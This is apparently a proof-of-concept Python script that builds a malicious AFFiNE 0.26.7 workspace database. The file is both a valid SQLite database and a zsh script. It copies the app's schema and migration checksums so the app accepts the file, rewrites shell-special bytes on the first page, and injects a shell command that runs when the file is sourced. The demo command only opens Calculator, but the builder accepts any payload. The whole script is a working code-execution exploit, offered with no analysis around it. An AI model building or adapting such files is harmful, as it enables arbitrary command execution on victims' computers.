#!/usr/bin/env python3
"""
Build the AFFiNE 0.26.7 SQLite/zsh polyglot used by the PoC.
"""

import sqlite3
import os
import sys
import struct
import subprocess
import hashlib

OUTPUT = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'affine-exploit.db')

# -- Payloads --

SHELL_PAYLOAD = 'open -a Calculator'

# -- Migration SQL (must match AFFiNE's production checksums) --

M1_SQL = '\nCREATE TABLE "meta" (\n  space_id VARCHAR PRIMARY KEY NOT NULL\n);\n\nCREATE TABLE "snapshots" (\n  doc_id VARCHAR PRIMARY KEY NOT NULL,\n  data BLOB NOT NULL,\n  created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP NOT NULL,\n  updated_at TIMESTAMP NOT NULL\n);\n\nCREATE TABLE "updates" (\n  doc_id VARCHAR NOT NULL,\n  created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP NOT NULL,\n  data BLOB NOT NULL,\n  PRIMARY KEY (doc_id, created_at)\n);\n\nCREATE TABLE "clocks" (\n  doc_id VARCHAR PRIMARY KEY NOT NULL,\n  timestamp TIMESTAMP NOT NULL\n);\n\nCREATE TABLE "blobs" (\n  key VARCHAR PRIMARY KEY NOT NULL,\n  data BLOB NOT NULL,\n  mime VARCHAR NOT NULL,\n  size INTEGER NOT NULL,\n  created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP NOT NULL,\n  deleted_at TIMESTAMP\n);\n\nCREATE TABLE "peer_clocks" (\n  peer VARCHAR NOT NULL,\n  doc_id VARCHAR NOT NULL,\n  remote_clock TIMESTAMP NOT NULL DEFAULT 0,\n  pulled_remote_clock TIMESTAMP NOT NULL DEFAULT 0,\n  pushed_clock TIMESTAMP NOT NULL DEFAULT 0,\n  PRIMARY KEY (peer, doc_id)\n);\nCREATE INDEX peer_clocks_doc_id ON peer_clocks (doc_id);\n '
M2_SQL = '\nCREATE TABLE "peer_blob_sync" (\n  peer VARCHAR NOT NULL,\n  blob_id VARCHAR NOT NULL,\n  uploaded_at TIMESTAMP,\n  PRIMARY KEY (peer, blob_id)\n);\nCREATE INDEX peer_blob_sync_peer ON peer_blob_sync (peer);\n '
M3_SQL = '\nCREATE TABLE idx_snapshots (\n  index_name TEXT PRIMARY KEY NOT NULL,\n  data BLOB NOT NULL,\n  created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP NOT NULL\n);\n'
M4_SQL = '\nCREATE TABLE "indexer_sync" (\n  doc_id VARCHAR PRIMARY KEY NOT NULL,\n  indexed_clock TIMESTAMP NOT NULL DEFAULT 0,\n  indexer_version INTEGER NOT NULL DEFAULT 0\n);\n '


def build(payload_text):
    """Build a PS=2048 polyglot with binary-patched page 1.

    With PS=2048, page 1 becomes an interior B-tree node. We patch all
    shell-special characters on page 1 to spaces, then inject the shell
    payload into the free space between cell pointers and cell content.
    This gives us:
      - Line 1: SQLite header -> "command not found" (non-fatal)
      - Line 2: payload -> executes
      - Line 3: "return 0" -> exits before reaching fatal parse errors
    """
    if os.path.exists(OUTPUT):
        os.remove(OUTPUT)

    conn = sqlite3.connect(OUTPUT)
    conn.execute('PRAGMA page_size = 2048')
    conn.execute('PRAGMA journal_mode = WAL')

    # Create the full production schema
    conn.execute('CREATE TABLE _sqlx_migrations (version BIGINT PRIMARY KEY NOT NULL, description TEXT NOT NULL, installed_on TIMESTAMP NOT NULL DEFAULT CURRENT_TIMESTAMP, success BOOLEAN NOT NULL, checksum BLOB NOT NULL, execution_time BIGINT NOT NULL DEFAULT 0)')
    conn.execute('CREATE TABLE "meta" (space_id VARCHAR PRIMARY KEY NOT NULL)')
    conn.execute('CREATE TABLE "snapshots" (doc_id VARCHAR PRIMARY KEY NOT NULL, data BLOB NOT NULL, created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP NOT NULL, updated_at TIMESTAMP NOT NULL)')
    conn.execute('CREATE TABLE "updates" (doc_id VARCHAR NOT NULL, created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP NOT NULL, data BLOB NOT NULL, PRIMARY KEY (doc_id, created_at))')
    conn.execute('CREATE TABLE "clocks" (doc_id VARCHAR PRIMARY KEY NOT NULL, timestamp TIMESTAMP NOT NULL)')
    conn.execute('CREATE TABLE "blobs" (key VARCHAR PRIMARY KEY NOT NULL, data BLOB NOT NULL, mime VARCHAR NOT NULL, size INTEGER NOT NULL, created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP NOT NULL, deleted_at TIMESTAMP)')
    conn.execute('CREATE TABLE "peer_clocks" (peer VARCHAR NOT NULL, doc_id VARCHAR NOT NULL, remote_clock TIMESTAMP NOT NULL DEFAULT 0, pulled_remote_clock TIMESTAMP NOT NULL DEFAULT 0, pushed_clock TIMESTAMP NOT NULL DEFAULT 0, PRIMARY KEY (peer, doc_id))')
    conn.execute('CREATE INDEX peer_clocks_doc_id ON peer_clocks (doc_id)')
    conn.execute('CREATE TABLE "peer_blob_sync" (peer VARCHAR NOT NULL, blob_id VARCHAR NOT NULL, uploaded_at TIMESTAMP, PRIMARY KEY (peer, blob_id))')
    conn.execute('CREATE INDEX peer_blob_sync_peer ON peer_blob_sync (peer)')
    conn.execute('CREATE TABLE idx_snapshots (index_name TEXT PRIMARY KEY NOT NULL, data BLOB NOT NULL, created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP NOT NULL)')
    conn.execute('CREATE TABLE "indexer_sync" (doc_id VARCHAR PRIMARY KEY NOT NULL, indexed_clock TIMESTAMP NOT NULL DEFAULT 0, indexer_version INTEGER NOT NULL DEFAULT 0)')

    # Insert migration records with production SHA-384 checksums
    for ver, name, sql in [(1, 'init_v2', M1_SQL), (2, 'add_blob_sync', M2_SQL), (3, 'add_idx_snapshots', M3_SQL), (4, 'add_indexer_sync', M4_SQL)]:
        checksum = hashlib.sha384(sql.encode('utf-8')).digest()
        conn.execute('INSERT INTO _sqlx_migrations (version, description, success, checksum) VALUES (?, ?, 1, ?)', (ver, name, checksum))
    conn.commit()

    # Create freelist pages so that loadDBFile's setSpaceId doesn't extend the
    # file past the appended payload
    conn.execute('CREATE TABLE _pad (x TEXT)')
    for i in range(5):
        conn.execute("INSERT INTO _pad VALUES (?)", ('P' * 1800,))
    conn.commit()
    for i in range(5):
        conn.execute("DELETE FROM _pad WHERE rowid = ?", (i + 1,))
    conn.commit()
    conn.execute('DROP TABLE _pad')
    conn.commit()

    freelist = conn.execute('PRAGMA freelist_count').fetchone()[0]
    pages = conn.execute('PRAGMA page_count').fetchone()[0]
    print(f'  Pages: {pages}, freelist: {freelist}')
    conn.close()

    # Checkpoint WAL into main file
    conn2 = sqlite3.connect(OUTPUT)
    conn2.execute("PRAGMA wal_checkpoint(TRUNCATE)")
    conn2.close()
    for ext in ['-wal', '-shm']:
        try: os.remove(OUTPUT + ext)
        except: pass

    # Quick sanity check
    conn = sqlite3.connect(OUTPUT)
    mig = conn.execute("SELECT description FROM _sqlx_migrations ORDER BY version ASC LIMIT 1").fetchone()
    integrity = conn.execute("PRAGMA integrity_check").fetchone()[0]
    conn.close()
    assert mig and mig[0] == 'init_v2', f'Migration check failed: {mig}'
    assert integrity == 'ok', f'Integrity check failed: {integrity}'
    print(f'  Migration: {mig[0]}, Integrity: {integrity}')

    PAGE_SIZE = 2048
    SHELL_SPECIALS = set(b"'\"()[]{}*?`&|;<>")

    with open(OUTPUT, 'rb') as f:
        data = bytearray(f.read())

    # Patch shell-special characters on page 1 to spaces.
    # Page 1 is an interior node; actual records live on child pages,
    # so patching key separators doesn't corrupt readable data.
    patched = 0
    for i in range(100, PAGE_SIZE):
        if data[i] in SHELL_SPECIALS:
            data[i] = 0x20
            patched += 1
    print(f'  Patched {patched} shell-specials on page 1')

    # Inject payload into page 1 free space (between cell pointers and content).
    pg1_n_cells = struct.unpack('>H', data[103:105])[0]
    pg1_cell_offset = struct.unpack('>H', data[105:107])[0]
    if pg1_cell_offset == 0: pg1_cell_offset = PAGE_SIZE
    free_start = 100 + 12 + pg1_n_cells * 2
    free_end = pg1_cell_offset
    free_size = free_end - free_start
    print(f'  Page 1 free space: {free_size} bytes (offset {free_start}-{free_end})')

    payload_bytes = b'\n' + payload_text.encode() + b'\nreturn 0\n'
    assert free_size >= len(payload_bytes), f'Need {len(payload_bytes)} bytes, have {free_size}'

    for j, b in enumerate(payload_bytes):
        data[free_start + j] = b
    print(f'  Payload injected at offset {free_start} ({len(payload_bytes)} bytes)')

    with open(OUTPUT, 'wb') as f:
        f.write(bytes(data))

    # Verify DB still readable after patching
    conn = sqlite3.connect(OUTPUT)
    mig = conn.execute("SELECT description FROM _sqlx_migrations ORDER BY version ASC LIMIT 1").fetchone()
    conn.close()
    assert mig and mig[0] == 'init_v2', f'Post-patch check failed: {mig}'

    return OUTPUT


def verify(path):
    """Run verification checks on the built polyglot."""
    ok = True

    conn = sqlite3.connect(path)
    tables = [r[0] for r in conn.execute("SELECT name FROM sqlite_master WHERE type='table'").fetchall()]
    integrity = conn.execute("PRAGMA integrity_check").fetchone()[0]
    mig = conn.execute("SELECT description FROM _sqlx_migrations ORDER BY installed_on ASC LIMIT 1").fetchone()
    conn.close()

    checks = [
        ('_sqlx_migrations', '_sqlx_migrations' in tables),
        ('meta table', 'meta' in tables),
        ('snapshots table', 'snapshots' in tables),
        ('updates table', 'updates' in tables),
        ('clocks table', 'clocks' in tables),
        ('indexer_sync table', 'indexer_sync' in tables),
        ('peer_clocks table', 'peer_clocks' in tables),
        ('migration = init_v2', mig and mig[0] == 'init_v2'),
        ('integrity', integrity == 'ok'),
    ]

    for name, passed in checks:
        status = '\033[32m PASS\033[0m' if passed else '\033[31m FAIL\033[0m'
        print(f'  [{status}] {name}')
        if not passed:
            ok = False

    # zsh sourcing test
    r = subprocess.run(['zsh', '-c', 'open() { :; }; source "$1" 2>/dev/null', 'zsh', path], capture_output=True, text=True)
    zsh_ok = r.returncode == 0
    status = '\033[32m PASS\033[0m' if zsh_ok else '\033[31m FAIL\033[0m'
    print(f'  [{status}] zsh sources without crash')
    if not zsh_ok:
        ok = False

    # Checkpoint survival
    conn = sqlite3.connect(path)
    conn.execute("PRAGMA wal_checkpoint(FULL)")
    conn.close()
    with open(path, 'rb') as f:
        data = f.read()
    ckpt_ok = b'calc' in data.lower()
    status = '\033[32m PASS\033[0m' if ckpt_ok else '\033[31m FAIL\033[0m'
    print(f'  [{status}] checkpoint preserves payload')
    if not ckpt_ok:
        ok = False

    return ok


if __name__ == '__main__':
    payload = SHELL_PAYLOAD

    print(f'\n\033[1mBuilding SQLite polyglot...\033[0m')
    path = build(payload)
    sz = os.path.getsize(path)
    print(f'  Output: {path} ({sz} bytes)\n')

    print(f'\033[1mVerifying...\033[0m')
    all_ok = verify(path)

    print()
    if all_ok:
        print(f'\033[32;1m  ALL CHECKS PASSED\033[0m')
    else:
        print(f'\033[31;1m  SOME CHECKS FAILED\033[0m')
        sys.exit(1)

    print(f'\n\033[1mPayload:\033[0m')
    for line in payload.strip().split('\n')[:5]:
        print(f'  {line}')
    if payload.count('\n') > 5:
        print(f'  ... ({payload.count(chr(10)) - 5} more lines)')
    print()
